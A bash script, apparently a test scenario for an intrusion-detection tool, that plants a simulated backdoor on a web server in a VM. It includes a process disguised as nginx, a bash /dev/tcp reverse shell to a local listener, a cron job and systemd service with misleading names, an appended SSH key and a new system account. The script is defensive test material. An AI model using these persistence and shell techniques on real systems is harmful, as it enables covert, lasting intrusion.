#!/usr/bin/env bash
# Attack: a backdoor on a web server, as an attacker would leave it. A web shell
# (a web-server-looking process that starts a shell), a reverse shell to a listener,
# and quiet ways back in: a cron job and a service with innocent names, an SSH key
# for user "deploy" and a new "svc-backup" account. Nothing is started that was not
# above; the cron job and service point at a file that does not exist.
# If /run/backdoor-light exists the shells are left out (a second host the attacker
# only used to come back later). Runs as root inside the VM. Expect: P3 P5 S1 S2 S3 A1.
set -euo pipefail
cd /

# 1. The web shell and the reverse shell (the same two as the webshell and
#    reverse-shell scenarios).
if [ ! -e /run/backdoor-light ]; then
py='
import ctypes, subprocess
ctypes.CDLL(None).prctl(15, b"nginx", 0, 0, 0)  # PR_SET_NAME
subprocess.Popen(["sh", "-c", "id; uname -a; sleep 3600; :"]).wait()  # a look around, as an attacker does
'
# Red Hat systems name the web account differently.
web=www-data
id "$web" >/dev/null 2>&1 || web=apache
id "$web" >/dev/null 2>&1 || web=nobody
setsid nohup runuser -u "$web" -- python3 -c "$py" </dev/null >/dev/null 2>&1 &
if ! command -v nc >/dev/null 2>&1 && command -v apt-get >/dev/null 2>&1; then
  DEBIAN_FRONTEND=noninteractive apt-get install -y -qq netcat-openbsd >/dev/null
fi
rm -f /tmp/.sys-nc && mkfifo -m 600 /tmp/.sys-nc
if command -v nc >/dev/null 2>&1; then
  setsid nohup nc -lk 127.0.0.1 4444 <>/tmp/.sys-nc >/dev/null 2>&1 &
else # Red Hat's images have no nc; the shell at the other end is the attack
  setsid nohup python3 -c 'import socket
s = socket.socket(); s.setsockopt(1, 2, 1); s.bind(("127.0.0.1", 4444)); s.listen(); held = []
while True: held.append(s.accept())' </dev/null >/dev/null 2>&1 &
fi
sleep 1
setsid nohup bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' </dev/null >/dev/null 2>&1 &
sleep 1
fi

# 2. A cron job and a service with names that look like they belong.
cat > /etc/cron.d/apt-news <<'CRON'
*/10 * * * * root /usr/local/lib/.netd-sync >/dev/null 2>&1
CRON
chmod 644 /etc/cron.d/apt-news
cat > /etc/systemd/system/systemd-netd-helper.service <<'UNIT'
[Unit]
Description=Network time helper

[Service]
ExecStart=/usr/local/lib/.netd-sync

[Install]
WantedBy=multi-user.target
UNIT
systemctl daemon-reload

# 3. An SSH key for deploy (a throwaway key, different from the persistence scenario's, whose private half was discarded)
#    and a new account.
id deploy >/dev/null 2>&1 || useradd --create-home --shell /bin/bash deploy
install -d -m 700 -o deploy -g deploy /home/deploy/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGjSlzD9wFQ8oZIWPRNvelyMY3mLfA3jSHa6FpVgiSNg ci@build-04' >> /home/deploy/.ssh/authorized_keys
chown deploy:deploy /home/deploy/.ssh/authorized_keys
chmod 600 /home/deploy/.ssh/authorized_keys
id svc-backup >/dev/null 2>&1 || useradd --system --create-home --shell /bin/bash svc-backup
